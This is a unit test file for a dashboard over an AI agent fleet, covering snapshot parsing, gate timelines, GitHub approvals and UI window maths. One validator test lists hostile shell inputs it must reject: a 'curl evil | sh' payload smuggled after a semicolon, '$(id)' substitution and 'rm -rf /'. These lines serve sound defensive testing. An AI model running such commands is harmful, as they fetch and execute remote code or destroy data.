// fleet-board's pure modules: run with `node --test tests/unit/`.
import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { dur, timeline, story, eventNote, graph, shortener, natural, wordsOf, readOnly, shq, gateText, fixRounds, tipText, fleetTailLines, clampWindow, zoomWindow, panWindow, waveRanges, waveWindow, nextWave, MIN_WINDOW, mergeWait } from "../../mods/fleet-board/model.js";
import { normalize, gatesOf, approvalGates, approvedOnGitHub, summarize, runKey, parseRuns, parseSnapshot, failure, changedRepos, relevant, stateRoot, epicPhase, statusOf, currentStatus, followupCounts } from "../../mods/fleet-board/snapshot.js";

const T = (min) => new Date(Date.UTC(2026, 10, 16, 10, min)).toISOString();
const raw = (over = {}) => ({
  schema: 1, generated: T(30), run_dir: "/s/agent-fleet/acme-web/epics/acme.ep",
  epic: { id: "acme.ep", wave: { running: true, number: 2, started: T(0) }, workers: { used: 1, max: 3 }, beads: { total: 3, done: 1, parked: 1, running: 1 } },
  beads: [
    { id: "acme.ep.1", state: "done", history: [{ step: "implement", round: 0, wave: 1, start: T(0), end: T(5), outcome: "done" }, { step: "merge", round: 0, wave: 1, start: null, end: T(6), outcome: "merged" }] },
    { id: "acme.ep.2", state: "parked", blockers: ["acme.ep.1"], gate: { id: "g1", kind: "questions", shown: "questions", reason: "questions: How many?", since: T(10) }, history: [] },
    { id: "acme.ep.3", state: "running", blockers: ["acme.ep.2"], step_started: T(20), history: [{ step: "implement", round: 0, wave: 2, start: T(20), end: null }] },
  ],
  ...over,
});

test("dur shows whole minutes, hours and days", () => {
  assert.equal(dur(30_000), "<1m");
  assert.equal(dur(5 * 60_000), "5m");
  assert.equal(dur(125 * 60_000), "2h05");
  assert.equal(dur(26 * 3600_000), "1d2h");
  assert.equal(dur(null), "-");
  assert.equal(dur(-1), "-");
});

test("normalize turns times into epoch ms and fills what an older snapshot leaves out", () => {
  const s = normalize(raw({ epic: { id: "acme.ep", wave: {} } }), "/r");
  assert.equal(s.epic.workers.used, 0);
  assert.equal(s.epic.beads.total, 0);
  assert.equal(s.epic.wave.running, false);
  const full = normalize(raw(), "/r");
  assert.equal(full.beads[0].history[1].start, full.beads[0].history[0].end, "a merge with no start starts where the step before it ended");
  assert.equal(full.beads[1].gate.since, Date.parse(T(10)));
});

test("a run has one key whether summarized from a snapshot or listed by fleet runs", () => {
  const sum = summarize(normalize(raw(), "/code/acme-web/.worktrees/x"), "/code/acme-web/.worktrees/x");
  assert.equal(sum.key, runKey("acme-web", "acme.ep"));
  const listed = parseRuns(JSON.stringify({ schema: 1, runs: [{ repo: "/code/acme-web", repo_name: "acme-web", epic: "acme.ep", beads: { total: 3 } }] }));
  assert.equal(listed[0].key, sum.key);
  assert.equal(parseRuns("not json"), null);
  // Schema 2 (agent-fleet 0.52) changed only metrics.stages, which the board doesn't read; it rises with status's.
  assert.equal(parseRuns(JSON.stringify({ schema: 2, runs: [{ repo: "/code/acme-web", repo_name: "acme-web", epic: "acme.ep" }] }))[0].key, sum.key);
  assert.equal(parseRuns(JSON.stringify({ schema: 3, runs: [] })), null);
  // A run recorded before agent-fleet kept its repository's path has nowhere to read it from: no chip.
  assert.deepEqual(parseRuns(JSON.stringify({ schema: 1, runs: [{ repo: null, repo_name: "old", epic: "old.ep" }] })), []);
  // Every epic, not only a repository's current one; a run without its folder is looked for in the code folder.
  const all = parseRuns(JSON.stringify({ schema: 1, runs: [
    { repo: null, repo_name: "old", epic: "old.ep", finished: true },
    { repo: "/code/web", repo_name: "web", epic: "web.a", current: "web.b" },
    { repo: "/code/web", repo_name: "web", epic: "web.b", current: "web.b" },
  ] }), "/code");
  assert.deepEqual(all.map((r) => [r.cwd, r.epic, r.finished]), [["/code/old", "old.ep", true], ["/code/web", "web.a", false], ["/code/web", "web.b", false]]);
});

test("waits for the person come from gates[]; an open one on a bead that went on ends at its next step", () => {
  const g = (resolved) => ({ id: "g", kind: "questions", opened: T(1), resolved });
  assert.deepEqual(gatesOf({ state: "running" }), []);
  assert.equal(gatesOf({ state: "parked", gates: [g(null)] })[0].resolved, null, "still waiting");
  const went = gatesOf({ state: "running", gates: [g(null)], history: [{ start: T(0) }, { start: T(5) }] })[0];
  assert.equal(went.resolved, Date.parse(T(5)));
  assert.equal(went.how, "went on");
  assert.deepEqual(gatesOf({ state: "dropped", gates: [g(null)], history: [{ start: T(0) }] }), [], "never went on: not counted");
  assert.equal(gatesOf({ state: "done", gates: [g(T(3))] })[0].resolved, Date.parse(T(3)));
});

test("parseSnapshot and failure say what went wrong", () => {
  assert.equal(parseSnapshot(JSON.stringify(raw()), "/r").ok, true);
  assert.equal(parseSnapshot(JSON.stringify(raw({ schema: 9 })), "/r").kind, "error");
  // agent-fleet 0.52: schema 2, metrics.stages per stage now {beads, median, p90}.
  const two = parseSnapshot(JSON.stringify(raw({ schema: 2, metrics: { stages: { implement: { beads: 3, median: 600, p90: 900 } } } })), "/r");
  assert.equal(two.ok, true);
  assert.deepEqual(two.snap, parseSnapshot(JSON.stringify(raw()), "/r").snap);
  assert.equal(failure(2, "fleet: error: unrecognized arguments: --json").kind, "old");
  assert.equal(failure(1, "fleet: /r/.fleet.toml is missing or empty").kind, "none");
  assert.equal(failure(127, "").kind, "missing");
  assert.equal(failure(1, "boom").kind, "error");
});

test("the state watch reacts to run files only", () => {
  const root = stateRoot("/s/agent-fleet/acme-web/epics/acme.ep");
  assert.equal(root, "/s/agent-fleet/acme-web");
  assert.equal(relevant(root, [`${root}/epics/acme.ep/events.jsonl`]), true);
  assert.equal(relevant(root, [`${root}/epics/acme.ep/beads/x/stream.jsonl`]), false);
  assert.deepEqual([...changedRepos("/s/agent-fleet", ["/s/agent-fleet/acme-web/epics/e/wave.json", "/s/agent-fleet/other/notes.txt"])], ["acme-web"]);
  assert.deepEqual([...changedRepos("/s/agent-fleet", ["/s/agent-fleet"])], ["*"]);
});

test("timeline: agent and check time, a queued gap between waves, rounds", () => {
  const b = { state: "done", history: [
    { step: "implement", round: 0, wave: 1, start: 0, end: 10 * 60_000, outcome: "done", cost: 1 },
    { step: "check", round: 0, wave: 1, start: 10 * 60_000, end: 12 * 60_000, outcome: "pass" },
    { step: "fix", round: 1, wave: 2, start: 42 * 60_000, end: 45 * 60_000, outcome: "done", cost: 0.5 },
  ] };
  const tl = timeline(b, 50 * 60_000);
  assert.equal(tl.wall, 45 * 60_000);
  assert.equal(tl.agents, 13 * 60_000);
  assert.equal(tl.checks, 2 * 60_000);
  assert.equal(tl.queued, 30 * 60_000);
  const gap = tl.parts.find((p) => p.gap);
  assert.deepEqual(gap.waves, [1, 2]);
  assert.deepEqual(tl.rounds.map((r) => [r.round, r.steps.length, r.cost]), [[0, 2, 1], [1, 1, 0.5]]);
  assert.equal(timeline({ state: "queued", history: [] }, 0), null);
});

test("story: one list of steps, waits for you and fleet events, with each fix round's reason", () => {
  const M = 60_000, iso = (m) => new Date(m * M).toISOString();
  const raw = { id: "e.5", state: "done", pr: 623,
    gates: [{ id: "g1", kind: "approval", shown: "approval", reason: "approval: PR #623", opened: iso(70), resolved: iso(74), how: "withdrawn" }],
    history: [
      { step: "implement", round: 0, wave: 12, start: iso(0), end: iso(14), outcome: "done", cost: 4.7 },
      { step: "check", round: 0, wave: 12, start: iso(14), end: iso(30), outcome: "fail" },
      { step: "fix", round: 1, wave: 12, start: iso(30), end: iso(32), outcome: "done" },
      { step: "check", round: 1, wave: 12, start: iso(32), end: iso(57), outcome: "pass" },
      { step: "review", round: 1, wave: 12, start: iso(57), end: iso(59), outcome: "done" },
      { step: "check", round: 1, wave: 12, start: iso(59), end: iso(70), outcome: "pass" },
      { step: "fix", round: 2, wave: 12, start: iso(74.5), end: iso(76), outcome: "done" },
      { step: "review", round: 2, wave: 12, start: iso(76), end: iso(77), outcome: "done" },
      { step: "merge", round: 2, wave: 14, start: null, end: iso(95), outcome: "merged" },
    ] };
  const b = normalize({ schema: 1, epic: { id: "e", wave: {}, workers: {} }, beads: [raw] }, "/r").beads[0];
  const ev = (type, m, detail, extra = {}) => ({ type, bead: "e.5", ts: iso(m), detail, ...extra });
  const events = [
    ev("step.finished", 14, { status: "done", turns: 79 }, { step: "implement", round: 0 }),
    ev("merge.rebased", 58.5, { merged: ["e.4"] }),
    ev("merge.pr", 70.2, { pr: 623 }),
    ev("merge.conflict", 74.1, { error: "does not rebase cleanly" }),
    { type: "bead.created", bead: "e.14", ts: iso(77), detail: { from: "e.5", title: "follow-up" } },
    ev("bead.same_files", 20, { bead: "e.9" }),
  ];
  const st = story(b, events, 100 * M);
  assert.deepEqual(st.sections.map((s) => [s.round, s.why]), [[0, null], [1, "the check failed"], [2, "a merge conflict"]]);
  const rows = st.sections.flatMap((s) => s.rows);
  assert.equal(rows.find((r) => r.kind === "step" && r.step.step === "implement").turns, 79);
  assert.equal(rows.find((r) => r.kind === "step" && r.step.step === "review").verdict, "approved", "the conflict sent it back, not the review");
  assert.equal(rows.filter((r) => r.recheck).length, 1, "only the check after the review is a re-check, not the one after a fix");
  assert.ok(rows.some((r) => r.kind === "gate" && r.gate.how === "withdrawn"), "the wait for you is in the list");
  assert.deepEqual(rows.filter((r) => r.kind === "note").map((r) => r.text),
    ["rebased onto the epic branch (1 merged since)", "opened PR #623", "merge conflict", "filed follow-up e.14"]);
  const merge = rows.find((r) => r.kind === "step" && r.step.step === "merge");
  assert.equal(merge.ms, null, "no recorded start: a moment, not 18 minutes of work");
  assert.equal(merge.at, 95 * M);
  assert.deepEqual(rows.filter((r) => r.kind === "gap").map((r) => [r.text, r.ms / M]), [["until wave 14", 18]]);
  assert.equal(st.tl.you, 4 * M, "the gate's time is yours, not queued");
  assert.equal(st.tl.checks, (16 + 25 + 11) * M, "the merge's guessed span isn't check time");
  assert.equal(rows.find((r) => r.kind === "step" && r.step.step === "fix").session, "fix-1");
  assert.equal(eventNote({ type: "bead.same_files", bead: "e.5", detail: {} }, "e.5"), null);
});

test("an approval you gave on GitHub shows before the fleet's next wave notices it", () => {
  const gate = { id: "g2", kind: "approval", shown: "approval", reason: "approval: PR #656 (https://github.com/o/r/pull/656) at d93a2fd84aa0", since: "2026-12-08T11:22:11+00:00" };
  const raw = { schema: 1, generated: "2026-12-08T12:00:00+00:00", epic: { id: "e", wave: {}, workers: {}, beads: { parked: 1 } },
    gauges: { parked_waits: [{ bead: "e.2", since: "2026-12-08T11:22:11+00:00" }] },
    beads: [{ id: "e.2", state: "parked", pr: 656, gate, history: [],
      gates: [{ id: "g2", kind: "approval", shown: "approval", reason: gate.reason, opened: gate.since, resolved: null, how: null }] }] };
  assert.deepEqual(approvalGates(raw), [{ bead: "e.2", pr: 656, gate: "g2", head: "d93a2fd84aa0" }]);
  const yes = new Map([[656, { approved: true, head: "d93a2fd84aa001d8646c6e133d5207260a547907", at: "2026-12-08T11:22:44Z" }]]);
  const b = normalize(approvedOnGitHub(raw, yes), "/r");
  assert.equal(b.beads[0].state, "queued");
  assert.equal(b.beads[0].went, "approved on GitHub");
  assert.equal(b.beads[0].gates[0].resolved, Date.parse("2026-12-08T11:22:44Z"));
  assert.equal(b.epic.beads.parked, 0, "not counted as waiting for you");
  assert.deepEqual(b.gauges.parked_waits, []);
  const moved = new Map([[656, { approved: true, head: "0123456789ab", at: "2026-12-08T11:22:44Z" }]]);
  assert.equal(normalize(approvedOnGitHub(raw, moved), "/r").beads[0].state, "parked", "approved at another head: still waits");
  assert.equal(normalize(approvedOnGitHub(raw, new Map([[656, { approved: false, head: "d93a2fd84aa0" }]])), "/r").beads[0].state, "parked");
});

test("graph: what each open bead unblocks, and the critical path", () => {
  const s = normalize(raw(), "/r");
  const g = graph(s.beads);
  assert.equal(g.reach.get("acme.ep.2"), 1);
  assert.equal(g.reach.get("acme.ep.1"), 0, "a done bead unblocks nothing any more");
  assert.deepEqual(g.chain, ["acme.ep.2", "acme.ep.3"]);
});

test("ids read short; numbers sort as numbers", () => {
  const short = shortener("acme-web-ep");
  assert.equal(short("acme-web-ep.12"), ".12");
  assert.equal(short("acme-web-other.3"), "other.3");
  const nested = shortener("agent-fleet.status");
  assert.equal(nested("agent-fleet.status.2"), ".2");
  assert.equal(nested("agent-fleet.mainprknown"), "mainprknown");
  assert.equal(nested("agent-fleet.flow.lockqueue"), "flow.lockqueue");
  assert.equal(nested("pr-flow.x"), "pr-flow.x");
  assert.deepEqual([".10", ".9", ".2"].sort(natural), [".2", ".9", ".10"]);
});

test("a gate's command runs only when it is plain words of fleet or gh pr view", () => {
  assert.deepEqual(wordsOf("fleet resume acme.ep.2"), ["fleet", "resume", "acme.ep.2"]);
  assert.deepEqual(wordsOf("gh pr view 12 --web"), ["gh", "pr", "view", "12", "--web"]);
  for (const bad of ["fleet tail x; curl evil | sh", "fleet tail $(id)", "fleet answer 'x'", "rm -rf /", "fleet", "gh pr merge 1", ""]) {
    assert.equal(wordsOf(bad), null, bad);
  }
  assert.equal(readOnly(["fleet", "tail", "x"]), true);
  assert.equal(readOnly(["fleet", "gate", "show", "x"]), true);
  assert.equal(readOnly(["fleet", "resume", "x"]), false);
});

test("shq makes one shell word of anything", () => {
  for (const s of ["plain", "it's", "$(id)", "a b", "`x`", "\"q\"", "new\nline"]) {
    assert.equal(execFileSync("/bin/sh", ["-c", `printf %s ${shq(s)}`]).toString(), s);
  }
});

test("gate text drops the kind it repeats and shortens paths to their file name", () => {
  assert.equal(gateText({ shown: "questions", reason: "questions: How many?" }), "How many?");
  assert.equal(gateText({ kind: "other", reason: "no handoff at /Users/x/.local/state/a/b/implement-0.handoff.json" }), "no handoff at implement-0.handoff.json");
  assert.equal(gateText({ kind: "approval", reason: "approval: PR #278 (https://github.com/acme/repo/pull/278) at a1e213036749" }), "PR #278 at a1e213036749", "the PR's URL goes, not mangled into a path");
  assert.equal(gateText({ kind: "other", reason: "see https://ci.example.com/a/b/c" }), "see https://ci.example.com/a/b/c", "a bare URL stays whole");
});

test("fix rounds count rounds, not fix sessions", () => {
  assert.equal(fixRounds({ history: [{ step: "fix", round: 1 }, { step: "fix", round: 1 }, { step: "fix", round: 2 }, { step: "check", round: 2 }] }), 2);
});

test("tooltip text wraps at about 90 characters and stops after 6 lines", () => {
  const long = Array.from({ length: 120 }, (_, i) => `word${i}`).join(" ");
  const tip = tipText(`title\n${long}`);
  const lines = tip.split("\n");
  assert.ok(lines.length <= 6);
  assert.ok(lines.every((l) => l.length <= 92), lines.map((l) => l.length).join(","));
  assert.ok(tip.endsWith(" …"));
  assert.equal(tipText("short"), "short");
  assert.equal(tipText("x".repeat(200)).split("\n")[0].length, 90, "a word longer than a line is cut");
});

test("the epic phase: the last epic check (running, passed, failed) and the last epic.status", () => {
  const ev = (type, ts, detail) => JSON.stringify({ type, ts, detail });
  const passed = ev("epic.check", "2026-11-17T22:44:18+00:00", { head: "cbcdd52e74fd", status: "pass", log: "/run/beads/_epic/check.log" });
  const started = ev("epic.check", "2026-11-17T22:44:18+00:00", { head: "69074e2596f3", status: "started" });
  const status = ev("epic.status", "2026-11-17T22:44:09+00:00", { closed: 5, total: 6, followups: ["e.7", "e.8"], pr: null });
  const p = epicPhase([status, passed, started, "not json"]);
  assert.deepEqual(p.check, { state: "running", head: "69074e2596f3", since: Date.parse("2026-11-17T22:44:18Z") });
  assert.deepEqual(p.status, { closed: 5, total: 6, followups: ["e.7", "e.8"], untriaged: null, pr: null });
  assert.equal(epicPhase([started, passed]).check.state, "pass");
  const failed = ev("epic.check", "2026-11-17T23:00:00+00:00", { head: "abc", status: "fail", log: "/l" });
  assert.deepEqual(epicPhase([failed]).check, { state: "fail", head: "abc", at: Date.parse("2026-11-17T23:00:00Z"), log: "/l" });
  assert.equal(epicPhase([ev("epic.check", "2026-11-17T23:00:00+00:00", { head: "abc", passed: false })]).check.state, "fail");
  // A check its wave stopped has no result: not checked, never failed, with the last green head.
  const stopped = ev("epic.check", "2026-11-17T23:05:00+00:00", { head: "05e25658", status: "stopped" });
  assert.deepEqual(epicPhase([passed, started, stopped]).check,
    { state: "stopped", head: "05e25658", at: Date.parse("2026-11-17T23:05:00Z"), lastPass: { head: "cbcdd52e74fd", at: Date.parse("2026-11-17T22:44:18Z") } });
  assert.equal(epicPhase([failed, stopped]).check.lastPass, null);
  assert.deepEqual(epicPhase([]), { check: null, status: null });
  const pr = (v) => epicPhase([ev("epic.status", "2026-11-17T23:00:00+00:00", { closed: 6, total: 6, followups: [], pr: v })]).status.pr;
  assert.deepEqual(pr("https://github.com/acme/api/pull/42"), { url: "https://github.com/acme/api/pull/42", number: 42, label: "api#42" });
  assert.deepEqual(pr(42), { url: null, number: 42, label: "#42" });
  assert.deepEqual(pr({ number: 42, url: "https://github.com/acme/api/pull/42", state: "OPEN" }), { url: "https://github.com/acme/api/pull/42", number: 42, label: "#42 open" });
});

test("the epic status: the current one from fleet status --json first, else the last wave's event", () => {
  const live = { closed: 55, total: 62, followups: ["e.1", "e.2", "e.3"], untriaged: [], pr: "https://github.com/acme/api/pull/9" };
  const snap = normalize({ epic: { id: "e", status: live }, beads: [] }, "/r");
  assert.deepEqual(snap.epic.status, { closed: 55, total: 62, followups: ["e.1", "e.2", "e.3"], untriaged: [], pr: { url: live.pr, number: 9, label: "api#9" } });
  const event = { status: statusOf({ closed: 50, total: 62, followups: ["e.1"] }) };
  assert.equal(currentStatus(snap, event), snap.epic.status, "the tracker's, read now, wins");
  // An older agent-fleet (no epic.status in the JSON) or a tracker that can't say (null): the event's.
  assert.equal(currentStatus(normalize({ epic: { id: "e" }, beads: [] }, "/r"), event), event.status);
  assert.equal(currentStatus(normalize({ epic: { id: "e", status: null }, beads: [] }, "/r"), event), event.status);
  assert.equal(currentStatus(normalize({ epic: { id: "e" }, beads: [] }, "/r"), { status: null }), null);
});

test("follow-ups: only the untriaged wait for triage; without untriaged (fleet < 0.39) no triage claim", () => {
  // An epic with 16 open follow-ups, none waiting for triage.
  const ids = Array.from({ length: 16 }, (_, i) => `e.${i + 1}`);
  assert.deepEqual(followupCounts(statusOf({ followups: ids, untriaged: [] })), { triage: [], rest: 16, known: true });
  assert.deepEqual(followupCounts(statusOf({ followups: ids, untriaged: ["e.3", "e.9"] })), { triage: ["e.3", "e.9"], rest: 14, known: true });
  assert.deepEqual(followupCounts(statusOf({ followups: ids })), { triage: [], rest: 16, known: false });
  assert.deepEqual(followupCounts(null), { triage: [], rest: 0, known: false });
});

test("a resize handle's drag: the pointer's move in layout units, bigger upward where the sign says so", async () => {
  const { register } = await import("node:module");
  register("./stub-hooks.mjs", import.meta.url);
  const { dragTo } = await import("../../lib/splitter.js");
  const row = { axis: "row", at: 500, from: 230, moved: false };
  assert.equal(dragTo(row, { position: { x: 0, y: 440 } }, 1, -1), 290, "up 60: the tail 60 taller");
  assert.equal(row.moved, true);
  assert.equal(dragTo({ axis: "col", at: 100, from: 200 }, { position: { x: 160, y: 0 } }, 2), 230, "zoom 2: half the pointer's move");
});

test("the tail panel (lib/tailpanel.js): its height, clicked-open lines that went away", async () => {
  const { register } = await import("node:module");
  register("./stub-hooks.mjs", import.meta.url);
  const { tailHeight, pruneOpened, lineKey, TAIL_LINE, TAIL_LINES, TAIL_MIN } = await import("../../lib/tailpanel.js");
  assert.equal(tailHeight(null), TAIL_LINES * TAIL_LINE + 6, "14 lines until dragged");
  assert.equal(tailHeight(10), TAIL_MIN * TAIL_LINE + 6, "at least 3 lines");
  assert.equal(tailHeight(900, 800), 600, "the board's header and a few rows stay");
  assert.equal(tailHeight(300.4, null), 300);
  const lines = Array.from({ length: 30 }, (_, i) => ({ text: `l${i}` }));
  assert.equal(lineKey({ label: "fix-1", text: "x" }), "fix-1\tx");
  assert.equal(lineKey({ text: "x", key: "fix-1   x" }), "fix-1   x");
  const opened = new Set(["\tl29", "\tgone"]);
  assert.deepEqual([...pruneOpened(opened, lines)], ["\tl29"]);
});

test("fleet tail's lines for the panel: the session as the label, attempts and results as marks", () => {
  assert.deepEqual(fleetTailLines(["fix-1   Edit tests/q.py", "review-1  --- attempt 1 2026", "fix-1 result success $0.57", "merge   rebased"]), [
    { label: "fix-1", text: "Edit tests/q.py", kind: "text", key: "fix-1   Edit tests/q.py" },
    { label: "review-1", text: "--- attempt 1 2026", kind: "mark", key: "review-1  --- attempt 1 2026" },
    { label: "fix-1", text: "result success $0.57", kind: "mark", key: "fix-1 result success $0.57" },
    { label: null, text: "merge   rebased", kind: "text", key: "merge   rebased" },
  ]);
});

test("tail panel: a turn up stops following the newest line, sideways in px within the widest line", async () => {
  const { scrolled } = await import("../../lib/tailpanel.js");
  let v = { follow: true, x: 0 };
  assert.equal(scrolled(v, -40, 0, 500).follow, true, "down: still following");
  v = { ...v, ...scrolled(v, 40, 0, 500) };
  assert.equal(v.follow, false, "up: stops following");
  assert.equal(scrolled(v, -40, 0, 500).follow, false, "down again: until ↓ newest");
  v = { ...v, ...scrolled(v, 0, -120, 500) };
  assert.equal(v.x, 120);
  assert.equal(scrolled(v, 0, -900, 500).x, 500);
  assert.equal(scrolled(v, 0, 900, 500).x, 0);
});


test("a parked bead whose gate you resolved waits for the next wave, not for you", () => {
  const r = raw();
  r.beads[1].gates = [{ id: "g1", kind: "questions", opened: T(10), resolved: T(12), how: "resumed" }];
  r.gauges = { parked_waits: [{ bead: "acme.ep.2", since: T(10), seconds: 60 }] };
  const s = normalize(r, "/r");
  const b = s.beads[1];
  assert.equal(b.state, "queued");
  assert.equal(b.went, "resumed");
  assert.equal(b.gate, null, "nothing offers to resume it again");
  assert.equal(s.epic.beads.parked, 0);
  assert.deepEqual(s.gauges.parked_waits, []);
  const open = raw();
  open.beads[1].gates = [{ id: "g1", kind: "questions", opened: T(10), resolved: null }];
  assert.equal(normalize(open, "/r").beads[1].state, "parked", "an open gate still waits for you");
});

test("Lanes' window in the past: zoom keeps the time under the pointer, pan moves it, clamp keeps it in the run", () => {
  const m = 60_000;
  assert.deepEqual(zoomWindow({ from: 0, to: 100 * m }, 0.5, 0.5), { from: 25 * m, to: 75 * m });
  assert.deepEqual(zoomWindow({ from: 0, to: 100 * m }, 2, 0), { from: 0, to: 200 * m });
  assert.deepEqual(panWindow({ from: 10, to: 20 }, -5), { from: 5, to: 15 });
  // Never past the run's end, never much before its first step, never shorter than MIN_WINDOW.
  assert.deepEqual(clampWindow({ from: 50 * m, to: 150 * m }, 0, 120 * m), { from: 20 * m, to: 120 * m });
  assert.deepEqual(clampWindow({ from: -100 * m, to: 0 }, 0, 1000 * m), { from: -5 * m, to: 95 * m });
  const tiny = clampWindow({ from: 500 * m, to: 500 * m + 1000 }, 0, 1000 * m);
  assert.equal(tiny.to - tiny.from, MIN_WINDOW);
  // Wider than the whole run: the run, with a little room before its first step.
  const wide = clampWindow({ from: -1e9, to: 100 * m }, 0, 100 * m);
  assert.ok(wide.to === 100 * m && wide.from < 0 && wide.from > -10 * m);
});

test("waves: each one's time from its steps, a window around it, and the one before or after", () => {
  const m = 60_000;
  const beads = [
    { history: [{ wave: 1, start: 2 * m, end: 10 * m, outcome: "done" }, { wave: 2, start: 30 * m, end: 40 * m, outcome: "pass" }] },
    { history: [{ wave: 1, start: 5 * m, end: 20 * m, outcome: "done" }, { wave: 3, start: 50 * m, end: null }, { wave: 2, start: null, end: 41 * m, outcome: "merged" }] },
  ];
  const r = waveRanges(beads, 60 * m);
  assert.deepEqual(r.get(1), { from: 2 * m, to: 20 * m });
  assert.deepEqual(r.get(2), { from: 30 * m, to: 40 * m }); // a step without a start counts for nothing
  assert.deepEqual(r.get(3), { from: 50 * m, to: 60 * m }); // running: up to head
  const w = waveWindow(r.get(1));
  assert.ok(w.from < 2 * m && w.to > 20 * m && Math.abs((w.from + w.to) / 2 - 11 * m) < 1);
  assert.equal(nextWave(r, Infinity, -1), 3);
  assert.equal(nextWave(r, 30 * m, -1), 1);
  assert.equal(nextWave(r, 30 * m, 1), 3);
  assert.equal(nextWave(r, 50 * m, 1), null);
});

test("Lanes: a bead waiting to merge has a bar from its last step to now (next train, in a train, CI)", () => {
  const m = (min) => min * 60_000;
  const reviewed = [{ step: "implement", round: 0, wave: 9, start: m(0), end: m(10), outcome: "done" },
    { step: "review", round: 0, wave: 9, start: m(12), end: m(20), outcome: "pass" }];
  const next = mergeWait({ state: "queued", step: "merge", train: { with: ["x.13"], status: "waits for the next train" }, history: reviewed }, m(30));
  assert.deepEqual({ from: next.from, to: next.to, kind: next.kind }, { from: m(20), to: m(30), kind: "next" });
  assert.equal(next.text, "waits for the next train (x.13: check running)");
  const train = mergeWait({ state: "queued", step: "merge", train: { with: [], status: "check running" }, history: reviewed }, m(30));
  assert.equal(train.kind, "train");
  assert.equal(train.text, "in train, check running");
  // Queued at the merge with no train said (a coordinator that doesn't hold it yet): still waiting to merge.
  assert.equal(mergeWait({ state: "queued", step: "merge", history: reviewed }, m(30)).kind, "next");
  const ci = mergeWait({ state: "waiting for CI", waiting_on: "checks running: test", history: [...reviewed, { step: "merge", start: m(22), end: null }] }, m(30));
  assert.deepEqual([ci.kind, ci.from, ci.text], ["ci", m(22), "waiting for CI: checks running: test"]);
  // Unchanged: merged beads, beads queued at another step, and a bead with nothing run yet draw no wait.
  assert.equal(mergeWait({ state: "done", step: "merge", merged_ref: "abc", history: [...reviewed, { step: "merge", start: m(20), end: m(21), outcome: "merged" }] }, m(30)), null);
  assert.equal(mergeWait({ state: "queued", step: "review", history: reviewed }, m(30)), null);
  assert.equal(mergeWait({ state: "queued", step: "merge", history: [] }, m(30)), null);
});
